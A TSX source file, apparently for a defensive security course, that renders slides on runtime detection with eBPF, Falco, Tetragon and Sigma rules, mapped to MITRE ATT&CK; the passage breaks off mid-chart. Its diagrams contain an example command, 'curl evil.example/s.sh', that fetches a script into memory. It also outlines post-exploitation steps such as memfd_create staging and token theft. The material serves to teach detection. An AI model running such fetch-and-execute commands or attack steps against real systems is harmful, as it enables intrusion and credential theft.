import type { Topic } from '@/types/content';
import { Callout } from '@/components/Callout';
import {
  CheckQuestion,
  CodeWalkthrough,
  Fragment,
  MetricChart,
  SequenceDiagram,
} from '@/primitives';

function ThreeAmAlertOnrampSvg() {
  return (
    <svg
      viewBox="0 0 840 318"
      style={{ width: '100%', height: 'auto', display: 'block', maxWidth: 840, margin: '0 auto' }}
      role="img"
      aria-label="Everyday 3 AM alert scenario showing a production web container unexpectedly spawning curl to download a script into memory, mapped to the three core questions of Detection and Incident Response"
    >
      <defs>
        <marker id="ir-onramp-red" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--danger)" />
        </marker>
        <marker id="ir-onramp-acc" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--accent)" />
        </marker>
      </defs>

      <rect x="10" y="8" width="820" height="302" rx="10" fill="var(--bg-elevated)" stroke="var(--border-strong)" strokeWidth="1.5" />
      <text x="26" y="30" fontSize="11.8" fontWeight="700" fill="var(--text)">
        3:00 AM Pager Alert: Why Did Our Web Server Just Run curl?
      </text>

      {/* Scenario flow row */}
      <rect x="26" y="48" width="166" height="86" rx="8" fill="var(--bg-subtle)" stroke="var(--border-strong)" strokeWidth="1.4" />
      <text x="109" y="72" textAnchor="middle" fontSize="10.8" fontWeight="700" fill="var(--text)">
        Prod Web Container
      </text>
      <text x="109" y="92" textAnchor="middle" fontSize="9.4" fontFamily="var(--font-mono)" fill="var(--text-secondary)">
        nginx (PID 4102)
      </text>
      <text x="109" y="112" textAnchor="middle" fontSize="9.0" fill="var(--text-muted)">
        Should only serve HTTP
      </text>

      <line x1="192" y1="91" x2="232" y2="91" stroke="var(--danger)" strokeWidth="2" markerEnd="url(#ir-onramp-red)" />
      <text x="212" y="82" textAnchor="middle" fontSize="8.4" fontFamily="var(--font-mono)" fill="var(--danger)">
        spawns
      </text>

      <rect x="236" y="48" width="210" height="86" rx="8" fill="var(--danger-soft)" stroke="var(--danger)" strokeWidth="1.5" />
      <text x="341" y="72" textAnchor="middle" fontSize="10.8" fontWeight="700" fill="var(--danger)">
        Unexpected Child Process
      </text>
      <text x="341" y="92" textAnchor="middle" fontSize="9.3" fontFamily="var(--font-mono)" fill="var(--text)">
        curl evil.example/s.sh
      </text>
      <text x="341" y="112" textAnchor="middle" fontSize="9.0" fill="var(--text-secondary)">
        Loads payload straight to RAM
      </text>

      <line x1="446" y1="91" x2="486" y2="91" stroke="var(--danger)" strokeWidth="2" markerEnd="url(#ir-onramp-red)" />
      <text x="466" y="82" textAnchor="middle" fontSize="8.4" fontFamily="var(--font-mono)" fill="var(--danger)">
        runs in
      </text>

      <rect x="490" y="48" width="160" height="86" rx="8" fill="var(--warn-soft)" stroke="var(--warn)" strokeWidth="1.4" />
      <text x="570" y="72" textAnchor="middle" fontSize="10.8" fontWeight="700" fill="var(--warn)">
        Memory Only
      </text>
      <text x="570" y="92" textAnchor="middle" fontSize="9.2" fontFamily="var(--font-mono)" fill="var(--text)">
        No file on disk!
      </text>
      <text x="570" y="112" textAnchor="middle" fontSize="9.0" fill="var(--text-secondary)">
        Vanishes on reboot
      </text>

      <line x1="650" y1="91" x2="684" y2="91" stroke="var(--accent)" strokeWidth="2" markerEnd="url(#ir-onramp-acc)" />
      <text x="667" y="82" textAnchor="middle" fontSize="8.4" fontFamily="var(--font-mono)" fill="var(--accent)">
        calls
      </text>

      <rect x="688" y="48" width="126" height="86" rx="8" fill="var(--purple-soft)" stroke="var(--purple)" strokeWidth="1.4" />
      <text x="751" y="72" textAnchor="middle" fontSize="10.8" fontWeight="700" fill="var(--purple)">
        External IP
      </text>
      <text x="751" y="92" textAnchor="middle" fontSize="9.1" fontFamily="var(--font-mono)" fill="var(--text)">
        198.51.100.44
      </text>
      <text x="751" y="112" textAnchor="middle" fontSize="9.0" fill="var(--text-secondary)">
        Steals keys/data
      </text>

      {/* Three core questions */}
      <rect x="26" y="154" width="248" height="104" rx="8" fill="var(--accent-soft)" stroke="var(--accent-border)" strokeWidth="1.4" />
      <text x="42" y="176" fontSize="10.6" fontWeight="700" fill="var(--accent)">
        Question 1: What happened?
      </text>
      <text x="42" y="196" fontSize="9.4" fill="var(--text)">
        Watch what programs ask the OS
      </text>
      <text x="42" y="212" fontSize="9.4" fill="var(--text)">
        kernel to do, and turn real attacks
      </text>
      <text x="42" y="228" fontSize="9.4" fill="var(--text-secondary)">
        into low-noise alerts.
      </text>
      <text x="42" y="246" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--accent)">
        Section 11.1 · eBPF, Falco, Sigma
      </text>

      <rect x="296" y="154" width="248" height="104" rx="8" fill="var(--warn-soft)" stroke="var(--warn-border)" strokeWidth="1.4" />
      <text x="312" y="176" fontSize="10.6" fontWeight="700" fill="var(--warn)">
        Question 2: Freeze evidence?
      </text>
      <text x="312" y="196" fontSize="9.4" fill="var(--text)">
        Cut the network without rebooting,
      </text>
      <text x="312" y="212" fontSize="9.4" fill="var(--text)">
        save fragile RAM before disk, and
      </text>
      <text x="312" y="228" fontSize="9.4" fill="var(--text-secondary)">
        avoid tipping off the attacker.
      </text>
      <text x="312" y="246" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--warn)">
        Section 11.2 · PICERL &amp; RFC 3227
      </text>

      <rect x="566" y="154" width="248" height="104" rx="8" fill="var(--ok-soft)" stroke="var(--ok-border)" strokeWidth="1.4" />
      <text x="582" y="176" fontSize="10.6" fontWeight="700" fill="var(--ok)">
        Question 3: Recover cleanly?
      </text>
      <text x="582" y="196" fontSize="9.4" fill="var(--text)">
        Hunt for silent hiding spots, reset
      </text>
      <text x="582" y="212" fontSize="9.4" fill="var(--text)">
        stolen identities, and rebuild from
      </text>
      <text x="582" y="228" fontSize="9.4" fill="var(--text-secondary)">
        locked backups older than the breach.
      </text>
      <text x="582" y="246" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--ok)">
        Section 11.3 · Hunt &amp; Clean-Room
      </text>

      <rect x="26" y="270" width="788" height="28" rx="6" fill="var(--ok-soft)" stroke="var(--ok-border)" />
      <text x="420" y="288" textAnchor="middle" fontSize="9.8" fontWeight="650" fill="var(--ok)">
        Panic instinct at 3 AM: &ldquo;Restart the container!&rdquo; — Real IR instinct: &ldquo;Cut egress, save RAM, inspect, then rebuild clean.&rdquo;
      </text>
    </svg>
  );
}

function EbpfFalcoTelemetrySvg() {
  return (
    <svg
      viewBox="0 0 840 340"
      style={{ width: '100%', height: 'auto', display: 'block', maxWidth: 840, margin: '0 auto' }}
      role="img"
      aria-label="Kernel eBPF telemetry architecture showing Falco and Tetragon attaching to Linux tracepoints and LSM hooks to stream execve, ptrace, memfd_create, and socket events over a zero-copy per-CPU ring buffer versus legacy auditd and bypassable user-space logs"
    >
      <defs>
        <marker id="ebpf-arr-danger" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--danger)" />
        </marker>
        <marker id="ebpf-arr-ok" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="var(--ok)" />
        </marker>
      </defs>

      {/* Top Panel: Kernel eBPF Telemetry Path */}
      <rect
        x="10"
        y="8"
        width="820"
        height="162"
        rx="10"
        fill="var(--bg-elevated)"
        stroke="var(--accent-border)"
        strokeWidth="1.5"
      />
      <text x="26" y="29" fontSize="11.5" fontWeight="700" fill="var(--accent)">
        A. Kernel eBPF Security Telemetry (Falco / Cilium Tetragon) — Non-Bypassable Syscall Visibility
      </text>

      <rect x="22" y="44" width="188" height="110" rx="8" fill="var(--danger-soft)" stroke="var(--danger)" strokeWidth="1.4" />
      <text x="116" y="66" textAnchor="middle" fontSize="10.4" fontWeight="700" fill="var(--danger)">
        1. Container / Host Process
      </text>
      <text x="116" y="84" textAnchor="middle" fontSize="9.1" fontFamily="var(--font-mono)" fill="var(--text)">
        memfd_create / execveat
      </text>
      <rect x="34" y="96" width="164" height="46" rx="5" fill="var(--bg-elevated)" stroke="var(--border)" />
      <text x="116" y="115" textAnchor="middle" fontSize="8.8" fill="var(--text-secondary)">
        Even raw syscalls bypassing
      </text>
      <text x="116" y="131" textAnchor="middle" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--text)">
        libc MUST trap to kernel
      </text>

      <line x1="210" y1="99" x2="238" y2="99" stroke="var(--danger)" strokeWidth="2" markerEnd="url(#ebpf-arr-danger)" />

      <rect x="242" y="44" width="268" height="110" rx="8" fill="var(--purple-soft)" stroke="var(--purple)" strokeWidth="1.5" />
      <text x="376" y="66" textAnchor="middle" fontSize="10.4" fontWeight="700" fill="var(--purple)">
        2. Kernel Tracepoints &amp; BPF LSM
      </text>
      <text x="376" y="84" textAnchor="middle" fontSize="9.1" fontFamily="var(--font-mono)" fill="var(--purple)">
        execve · ptrace · connect · openat
      </text>
      <rect x="254" y="96" width="244" height="46" rx="5" fill="var(--bg-elevated)" stroke="var(--border)" />
      <text x="376" y="115" textAnchor="middle" fontSize="8.8" fill="var(--text-secondary)">
        eBPF Verifier proves bounded loops;
      </text>
      <text x="376" y="131" textAnchor="middle" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--text)">
        enriches PID, UID, cgroup &amp; pod ID
      </text>

      <line x1="510" y1="99" x2="538" y2="99" stroke="var(--ok)" strokeWidth="2" markerEnd="url(#ebpf-arr-ok)" />

      <rect x="542" y="44" width="276" height="110" rx="8" fill="var(--ok-soft)" stroke="var(--ok)" strokeWidth="1.5" />
      <text x="680" y="66" textAnchor="middle" fontSize="10.4" fontWeight="700" fill="var(--ok)">
        3. Ring Buffer -&gt; Falco / SIEM
      </text>
      <text x="680" y="84" textAnchor="middle" fontSize="9.0" fontFamily="var(--font-mono)" fill="var(--ok)">
        Zero-copy BPF_MAP_TYPE_RINGBUF
      </text>
      <rect x="554" y="96" width="252" height="46" rx="5" fill="var(--bg-elevated)" stroke="var(--border)" />
      <text x="680" y="115" textAnchor="middle" fontSize="8.8" fill="var(--text-secondary)">
        Evaluates behavioral rules in user space
      </text>
      <text x="680" y="131" textAnchor="middle" fontSize="8.8" fontFamily="var(--font-mono)" fill="var(--text)">
        (or Tetragon enforces SIGKILL inline)
      </text>

      {/* Bottom Panel: Architecture Trade-Offs */}
      <rect
        x="10"
        y="182"
        width="820"
        height="150"
        rx="10"
        fill="var(--bg-elevated)"
        stroke="var(--border-strong)"
        strokeWidth="1.5"
      />
      <text x="26" y="204" fontSize="11.5" fontWeight="700" fill="var(--text)">
        B. Telemetry Layer Comparison: Why Kernel eBPF Displaced User-Space Hooks &amp; Heavy auditd
      </text>

      <rect x="22" y="218" width="250" height="100" rx="7" fill="var(--danger-soft)" stroke="var(--danger)" strokeWidth="1.3" />
      <text x="147" y="239" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--danger)">
        User-Space Logs / LD_PRELOAD
      </text>
      <text x="147" y="257" textAnchor="middle" fontSize="8.9" fill="var(--text-secondary)">
        Lives in attacker-controlled memory.
      </text>
      <text x="147" y="274" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--text)">
        Bypassed by static Go/Rust ELF
      </text>
      <text x="147" y="291" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--danger)">
        or direct syscall instructions.
      </text>

      <rect x="294" y="218" width="252" height="100" rx="7" fill="var(--warn-soft)" stroke="var(--warn)" strokeWidth="1.3" />
      <text x="420" y="239" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--warn)">
        Linux auditd (Netlink Queue)
      </text>
      <text x="420" y="257" textAnchor="middle" fontSize="8.9" fill="var(--text-secondary)">
        Serializes string records over Netlink.
      </text>
      <text x="420" y="274" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--text)">
        High CPU cost on fork/exec storms;
      </text>
      <text x="420" y="291" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--warn)">
        drops events if backlog fills.
      </text>

      <rect x="568" y="218" width="250" height="100" rx="7" fill="var(--ok-soft)" stroke="var(--ok)" strokeWidth="1.4" />
      <text x="693" y="239" textAnchor="middle" fontSize="10.2" fontWeight="700" fill="var(--ok)">
        eBPF (Falco / Tetragon)
      </text>
      <text x="693" y="257" textAnchor="middle" fontSize="8.9" fill="var(--text-secondary)">
        Filters in-kernel before copying.
      </text>
      <text x="693" y="274" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--text)">
        Captures cgroup, parent PID,
      </text>
      <text x="693" y="291" textAnchor="middle" fontSize="8.9" fontFamily="var(--font-mono)" fill="var(--ok)">
        and /proc/&lt;pid&gt;/exe (deleted).
      </text>
    </svg>
  );
}

const ONRAMP_GLOSSARY = [
  { term: 'MITRE ATT&CK', def: 'A shared catalog of real-world attacker steps (execution, stealth, credential theft, exfiltration) used to name and spot behaviors.' },
  { term: 'eBPF', def: 'Extended Berkeley Packet Filter — tiny sandboxed programs that run safely inside the Linux kernel to observe every system call.' },
  { term: 'Falco', def: 'An open-source runtime sensor using eBPF to watch container syscalls and emit passive JSON alerts when rules match.' },
  { term: 'Cilium Tetragon', def: 'An eBPF security agent that can not only alert, but stop forbidden syscalls inline inside the kernel (for example with SIGKILL).' },
  { term: 'Sigma', def: 'A vendor-neutral YAML rule format written once and compiled into query syntax for Splunk, Elastic, or OpenSearch.' },
  { term: 'Detection-as-Code (DaC)', def: 'Storing detection rules in Git and running automated replay tests in CI so broken rules and alert storms are caught before deploy.' },
  { term: 'Signal-to-Noise Ratio (SNR)', def: 'How many alerts are real attacks compared to harmless false alarms. Low SNR causes analyst burnout and missed breaches.' },
  { term: 'PICERL', def: 'The 6-step Incident Response playbook: Preparation, Identification, Containment, Eradication, Recovery, and Lessons Learned.' },
  { term: 'Order of Volatility (RFC 3227)', def: 'The forensic rule to save the most fragile evidence first (registers and RAM) before durable data (disks and cloud logs).' },
  { term: 'Threat Hunting', def: 'Proactively searching past logs with a concrete hypothesis to uncover quiet attackers before any alert fires.' },
  { term: 'Clean-Room Recovery', def: 'Rebuilding fresh servers from trusted images and verified locked backups older than the breach, rather than patching infected hosts.' },
];

export const runtimeDetectionAndTelemetryTopic: Topic = {
  id: 'runtime-detection-and-telemetry',
  number: '11.1',
  title: 'Runtime Detection & Kernel eBPF Telemetry',
  summary:
    'Start from a plain-English 3 AM alert, map adversary behavior across the MITRE ATT&CK kill chain, contrast Linux auditd with kernel eBPF sensors (Falco and Tetragon), write portable Sigma behavioral rules without alert fatigue, and triage fileless binaries in /proc.',
  status: 'ready',
  sections: [
    {
      id: 'mitre-ebpf-sigma-and-triage',
      number: '11.1.1',
      title: 'Kill Chains, Kernel eBPF Telemetry, Sigma Hygiene & Syscall Triage',
      depth: 'internals',
      summary:
        'Detect post-compromise execution at the kernel syscall boundary using eBPF ring buffers, portable Sigma rules, and /proc/<pid>/exe forensics.',
      terms: [
        'MITRE ATT&CK',
        'eBPF (extended Berkeley Packet Filter)',
        'Falco',
        'Cilium Tetragon',
        'Sigma Rules',
        'memfd_create',
      ],
      slides: [
        {
          id: 'ir-onramp-3am-alert',
          title: 'Start Here: A 3 AM Container Alert & Plain-English Map',
          subtitle: 'Before diving into kernel hooks and cloud playbooks, picture one tiny real-world alert',
          tag: 'On-Ramp · Plain English',
          fragments: 1,
          takeaway:
            'Every tool in Chapter 11 exists to answer three plain questions when a server acts strangely: What happened? How do we freeze evidence without tipping off the attacker? How do we recover cleanly?',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.8rem' }}>
              <Fragment index={0}>
                <ThreeAmAlertOnrampSvg />
              </Fragment>

              <Fragment index={1}>
                <div
                  style={{
                    display: 'grid',
                    gridTemplateColumns: 'repeat(2, minmax(0, 1fr))',
                    gap: '0.45rem',
                  }}
                >
                  {ONRAMP_GLOSSARY.map((item) => (
                    <div
                      key={item.term}
                      style={{
                        minWidth: 0,
                        padding: '0.45rem 0.65rem',
                        borderRadius: 7,
                        border: '1px solid var(--border)',
                        background: 'var(--bg-elevated)',
                        fontSize: '0.78rem',
                        lineHeight: 1.4,
                      }}
                    >
                      <strong style={{ color: 'var(--accent)' }}>{item.term}:</strong>{' '}
                      <span style={{ color: 'var(--text-secondary)' }}>{item.def}</span>
                    </div>
                  ))}
                </div>
              </Fragment>
            </div>
          ),
          notes: (
            <>
              <p>
                Imagine getting paged at 3:00 AM with a single line of text: inside your production web container, <code>nginx</code> (a web server that only ever answers HTTP requests) just launched <code>curl</code> to download a script straight into memory and connected to an unknown external IP address. Your first instinct might be &ldquo;delete the pod and go back to sleep!&rdquo; — but if you do that, the memory-only script disappears forever, you never learn how the attacker got in, and they walk right back in ten minutes later.
              </p>
              <p>
                The diagram above breaks Chapter 11 into three everyday questions. <strong>Section 11.1</strong> answers <em>&ldquo;What happened?&rdquo;</em> by watching what programs ask the Linux kernel to do and turning suspicious behaviors into low-noise alerts. <strong>Section 11.2</strong> answers <em>&ldquo;How do we freeze evidence without tipping off the attacker?&rdquo;</em> by cutting network access while keeping memory alive long enough to capture proof. <strong>Section 11.3</strong> answers <em>&ldquo;How do we recover cleanly?&rdquo;</em> by testing rules in code, hunting silently through historical logs, and rebuilding onto fresh servers from locked backups.
              </p>
              <p>
                Use the plain-English glossary cards below the diagram as your cheat sheet as you read — every single one of those terms will be unpacked with a concrete worked example in the slides that follow.
              </p>
            </>
          ),
        },
        {
          id: 'mitre-attack-kill-chain',
          title: 'The MITRE ATT&CK Kill Chain & Behavioral Detection',
          subtitle: 'Every preventive control fails eventually—runtime detection shrinks attacker dwell time',
          tag: 'Concept · Threat Detection',
          fragments: 2,
          takeaway:
            'Detection engineering shifts from brittle file hashes to adversary behaviors across the MITRE ATT&CK chain because attackers must invoke OS primitives to persist, steal credentials, and exfiltrate.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.8rem' }}>
              <Fragment index={0}>
                <SequenceDiagram
                  title="MITRE ATT&CK Post-Exploitation Chain Across Trust Boundaries"
                  actors={[
                    { id: 'ext', label: 'Adversary', sublabel: 'External origin' },
                    { id: 'pod', label: 'App Container', sublabel: 'Unprivileged workload' },
                    { id: 'host', label: 'Kernel / IAM', sublabel: 'Telemetry boundary' },
                  ]}
                  steps={[
                    {
                      from: 'ext',
                      to: 'pod',
                      label: 'Initial Access & Execution (Remote Code Execution)',
                      detail: 'Exploits application input or supply-chain hook to spawn an unexpected child shell (/bin/sh) inside a distroless or web container.',
                      kind: 'fault',
                    },
                    {
                      from: 'pod',
                      to: 'host',
                      label: 'Persistence & Defense Evasion (memfd_create)',
                      detail: 'Stages an Executable and Linkable Format (ELF) binary in anonymous memory via memfd_create() or tampers with crontab / systemd units to evade disk antivirus.',
                      kind: 'fault',
                    },
                    {
                      from: 'pod',
                      to: 'host',
                      label: 'Credential Access & Lateral Movement',
                      detail: 'Reads Kubernetes ServiceAccount tokens, queries cloud Instance Metadata Service (IMDS), or inspects /proc/<pid>/mem via ptrace.',
                      kind: 'fault',
                    },
                    {
                      from: 'host',
                      to: 'ext',
                      label: 'Exfiltration & Command-and-Control (C2)',
                      detail: 'Opens outbound TLS or DNS tunnel from a workload whose network profile normally serves inbound HTTP only.',
                      kind: 'fault',
                    },
                  ]}
                />
              </Fragment>

              <Fragment index={1}>
                <div
                  style={{
                    display: 'grid',
                    gridTemplateColumns: 'repeat(2, minmax(0, 1fr))',
                    gap: '0.6rem',
                  }}
                >
                  <div
                    style={{
                      minWidth: 0,
                      padding: '0.6rem 0.75rem',
                      borderRadius: 8,
                      border: '1px solid var(--danger-border)',
                      background: 'var(--danger-soft)',
                      fontSize: '0.8rem',
                      lineHeight: 1.45,
                    }}
                  >
                    <strong style={{ color: 'var(--danger)' }}>Brittle IOC Hash (Easy to Evade)</strong>
                    <div style={{ marginTop: 4, color: 'var(--text-secondary)' }}>
                      Alert only on <code>sha256 == 9f81c2…</code>. Attacker appends 1 unused comment byte, recompiles in 50 ms, gets hash <code>3a04be…</code>, and walks straight past the rule.
                    </div>
                  </div>
                  <div
                    style={{
                      minWidth: 0,
                      padding: '0.6rem 0.75rem',
                      borderRadius: 8,
                      border: '1px solid var(--ok-border)',
                      background: 'var(--ok-soft)',
                      fontSize: '0.8rem',
                      lineHeight: 1.45,
                    }}
                  >
                    <strong style={{ color: 'var(--ok)' }}>Behavioral TTP (Hard to Evade)</strong>
                    <div style={{ marginTop: 4, color: 'var(--text-secondary)' }}>
                      Alert on <code>nginx → /bin/sh → memfd_create()</code> + outbound <code>connect()</code>. Even if the malware is rewritten from scratch, it still has to ask the kernel for those calls.
                    </div>
                  </div>
                </div>
              </Fragment>

              <Fragment index={2}>
                <Callout kind="invariant" title="Acronym Expansion & Detection First Principle">
                  <strong>MITRE ATT&amp;CK</strong> (Adversarial Tactics, Techniques, and Common Knowledge) catalogs adversary behavior after entry. An <strong>IOC</strong> (Indicator of Compromise) is a fragile static artifact like an IP address or SHA-256 hash; a <strong>TTP</strong> (Tactic, Technique, and Procedure) describes <em>how</em> the attacker behaves. Other terms in the diagram: <strong>RCE</strong> (Remote Code Execution), <strong>ELF</strong> (Linux executable format), <strong>IMDS</strong> (cloud metadata endpoint handing out temporary credentials), <strong>PID</strong> (Process ID), and <strong>C2</strong> (Command-and-Control server).
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <>
              <p>
                Walk through the sequence diagram from top to bottom as a story about what happens <em>after</em> a bug lets an attacker in. Step 1 shows the web container unexpectedly spawning a shell (<code>/bin/sh</code>). Step 2 shows the attacker trying to stay hidden by calling <code>memfd_create()</code> — a Linux system call that creates an anonymous file strictly in RAM so no malware file ever touches disk. Step 3 shows credential hunting: reading Kubernetes tokens or querying the cloud metadata service (IMDS) for temporary cloud keys. Step 4 shows data leaving over an outbound connection to the attacker&apos;s Command-and-Control (C2) server.
              </p>
              <p>
                Now compare the two side-by-side cards below the diagram. This illustrates David Bianco&apos;s <strong>Pyramid of Pain</strong>: rotating a static IOC (like a file hash or IP address) takes an attacker milliseconds, so hash-only rules fail against slightly modified payloads. Behavioral rules targeting TTPs force the attacker to invent a completely different way to run code and talk over the network — which is much harder.
              </p>
              <p>
                Every step in this chain leaves tracks in a different layer: process trees and system calls in the Linux kernel, cloud API calls in CloudTrail or Kubernetes audit logs, and unusual outbound destinations in DNS/network flow logs. Reducing <strong>dwell time</strong> (how long an attacker lingers unnoticed) depends on watching those behaviors continuously.
              </p>
            </>
          ),
          references: [
            {
              label: 'MITRE ATT&CK: Design and Philosophy',
              authors: 'B. E. Strom, A. Applebaum, D. P. Miller, K. C. Nickels, A. G. Pennington, C. B. Thomas',
              venue: 'MITRE Technical Report',
              year: 2018,
            },
          ],
        },
        {
          id: 'ebpf-falco-tetragon-telemetry',
          title: 'Kernel Telemetry: auditd vs. eBPF (Falco & Cilium Tetragon)',
          subtitle: 'Observing execve, ptrace, memfd_create, and socket exits safely inside the Linux kernel',
          tag: 'Internals · Kernel Telemetry',
          fragments: 2,
          takeaway:
            'Kernel eBPF tracepoints and BPF Linux Security Module (LSM) hooks filter events in-kernel and stream structured metadata over a zero-copy ring buffer, avoiding auditd Netlink drops and user-space bypasses.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.8rem' }}>
              <Fragment index={0}>
                <EbpfFalcoTelemetrySvg />
              </Fragment>

              <Fragment index={1}>
                <div style={{ overflowX: 'auto' }}>
                  <table
                    style={{
                      width: '100%',
                      borderCollapse: 'collapse',
                      fontSize: '0.79rem',
                      background: 'var(--bg-elevated)',
                      border: '1px solid var(--border)',
                    }}
                  >
                    <thead>
                      <tr style={{ background: 'var(--bg-subtle)' }}>
                        <th style={{ textAlign: 'left', padding: '0.45rem 0.6rem', borderBottom: '1px solid var(--border)' }}>Sensor</th>
                        <th style={{ textAlign: 'left', padding: '0.45rem 0.6rem', borderBottom: '1px solid var(--border)' }}>Where It Runs</th>
                        <th style={{ textAlign: 'left', padding: '0.45rem 0.6rem', borderBottom: '1px solid var(--border)' }}>Action Mode</th>
                        <th style={{ textAlign: 'left', padding: '0.45rem 0.6rem', borderBottom: '1px solid var(--border)' }}>Under Heavy Load</th>
                      </tr>
                    </thead>
                    <tbody>
                      <tr>
                        <td style={{ padding: '0.42rem 0.6rem', borderBottom: '1px solid var(--border)' }}><strong>Linux auditd</strong></td>
                        <td style={{ padding: '0.42rem 0.6rem', borderBottom: '1px solid var(--border)', color: 'var(--text-secondary)' }}>Kernel → Netlink string queue</td>
                        <td style={{ padding: '0.42rem 0.6rem', borderBottom: '1px solid var(--border)', color: 'var(--text-secondary)' }}>Passive text log</td>
                        <td style={{ padding: '0.42rem 0.6rem', borderBottom: '1px solid var(--border)', color: 'var(--warn)' }}>High CPU; drops events if backlog fills</td>
                      </tr>
                      <tr>
                        <td style={{ padding: '0.42rem 0.6rem', borderBottom: '1px solid var(--border)' }}><strong>Falco (eBPF)</strong></td>
                        <td style={{ padding: '0.42rem 0.6rem', borderBottom: '1px solid var(--border)', color: 'var(--text-secondary)' }}>Kernel tracepoints + ring buffer</td>
                        <td style={{ padding: '0.42rem 0.6rem', borderBottom: '1px solid var(--border)', color: 'var(--accent)' }}>Passive JSON alert (async)</td>
                        <td style={{ padding: '0.42rem 0.6rem', borderBottom: '1px solid var(--border)', color: 'var(--ok)' }}>Filters in-kernel before copying</td>
                      </tr>
                      <tr>
                        <td style={{ padding: '0.42rem 0.6rem' }}><strong>Cilium Tetragon</strong></td>
                        <td style={{ padding: '0.42rem 0.6rem', color: 'var(--text-secondary)' }}>Kernel tracepoints + BPF LSM hook</td>
                        <td style={{ padding: '0.42rem 0.6rem', color: 'var(--ok)' }}>Alert <em>or</em> inline <code>SIGKILL</code></td>
                        <td style={{ padding: '0.42rem 0.6rem', color: 'var(--ok)' }}>Synchronous block before syscall returns</td>
                      </tr>
                    </tbody>
                  </table>
                </div>
              </Fragment>

              <Fragment index={2}>
                <Callout kind="production" title="Falco Passive Alert vs. Tetragon Inline Enforcement (And Plain-English Terms)">
                  <ul style={{ margin: 0, paddingLeft: '1.15rem', display: 'flex', flexDirection: 'column', gap: '0.35rem' }}>
                    <li>
                      <strong>Async Alerting (Falco):</strong> Verified <strong>eBPF</strong> probes attach metadata (Process ID, User ID, and <code>cgroup</code> — the Linux resource group identifying which container owns a process) and stream matches over a ring buffer to a <strong>SIEM</strong> (Security Information and Event Management, the central log-search platform). <code>--modern-bpf</code> uses <strong>BTF/CO-RE</strong> (built-in kernel type metadata on Linux <code>&gt;= 5.8</code>) so one binary runs across kernel versions without recompiling.
                    </li>
                    <li>
                      <strong>Inline Enforcement (Cilium Tetragon):</strong> Hooks <strong>BPF LSM</strong> (Linux Security Module) synchronously to kill a forbidden syscall via <code>SIGKILL</code> <em>before</em> it finishes. Always roll out new policies in observe-only mode first and monitor ring-buffer drop counters so an untuned rule never kills healthy production traffic.
                    </li>
                  </ul>
                </Callout>
              </Fragment>
            </div>
          ),
          notes: (
            <>
              <p>
                Panel A of the diagram traces a single suspicious system call from left to right. Box 1 reminds us why attackers cannot hide from the kernel: a statically compiled Go or Rust binary can skip shared C libraries like <code>libc</code> (which defeats <code>LD_PRELOAD</code> user-space hooks), but it <em>still</em> must trap into the Linux kernel to spawn a process (<code>execve</code> / <code>execveat</code>), create anonymous memory (<code>memfd_create</code>), attach to another process (<code>ptrace</code>), or open a socket (<code>connect</code>).
              </p>
              <p>
                In Box 2, the kernel&apos;s built-in <strong>eBPF Verifier</strong> mathematically checks the tiny monitoring program before loading it — proving it cannot crash the kernel or run an infinite loop. While inside the kernel, the probe attaches trustworthy identity tags (PID, UID, cgroup, pod ID) that user-space malware cannot spoof. Box 3 passes only matching events across a fast, zero-copy per-CPU ring buffer to Falco (for asynchronous alerts) or Tetragon (for inline policy blocking).
              </p>
              <p>
                Panel B and the comparison table explain why fleets moved away from legacy <code>auditd</code>. Because <code>auditd</code> formats text records and pushes them through a single Netlink queue, heavy container fork/exec bursts overflow the queue and silently drop forensic records right when you need them most. Remember the practical rollout habit in the callout: start Tetragon in audit/observe mode first so a noisy rule pages an engineer instead of taking down checkout!
              </p>
            </>
          ),
          references: [
            {
              label: 'Linux Kernel Documentation — eBPF & BPF LSM Hooks',
              venue: 'kernel.org',
              year: 2024,
            },
            {
              label: 'CNCF Falco & Cilium Tetragon Runtime Security Architecture',
              venue: 'CNCF / eBPF Foundation',
              year: 2024,
            },
          ],
        },
        {
          id: 'sigma-rules-and-snr-hygiene',
          title: 'Portable Sigma Rules & Alert Signal-to-Noise Hygiene',
          subtitle: 'Avoiding SOC alert fatigue by pairing behavioral invariants with strict baseline suppression',
          tag: 'Mechanism · Detection Engineering',
          fragments: 2,
          takeaway:
            'A noisy rule that fires 500 false positives a day is functionally disabled; portable Sigma rules must correlate process ancestry, container immutability, and unexpected egress.',
          visual: (
            <div style={{ display: 'flex', flexDirection: 'column', gap: '0.78rem' }}>
              <Fragment index={0}>
                <MetricChart
                  title="Daily False-Positive Alert Volume per 1,000 Pods (Lower = Higher Signal)"
                  defaultScale="log"
                  items={[
                    {
                      label: 'Raw auditd execve logging (unfiltered)',
                      sublabel: 'Alerts on every shell/cron/healthcheck invocation',
                      value: 48000,
                      displayValue: '~48,000 / day',
                      tone: 'danger',
                    },
                    {
                      label: 'Naive Indicator of Compromise (IOC) / IP blocklist',
                      sublabel: 'High churn; misses novel infrastructure',
                      value: 1200,
                      displayValue: '~1,200 / day',
                      tone: 'warn',
                    },
                    {
                      label: 'Single-signal Falco rule (e.g. curl run)',
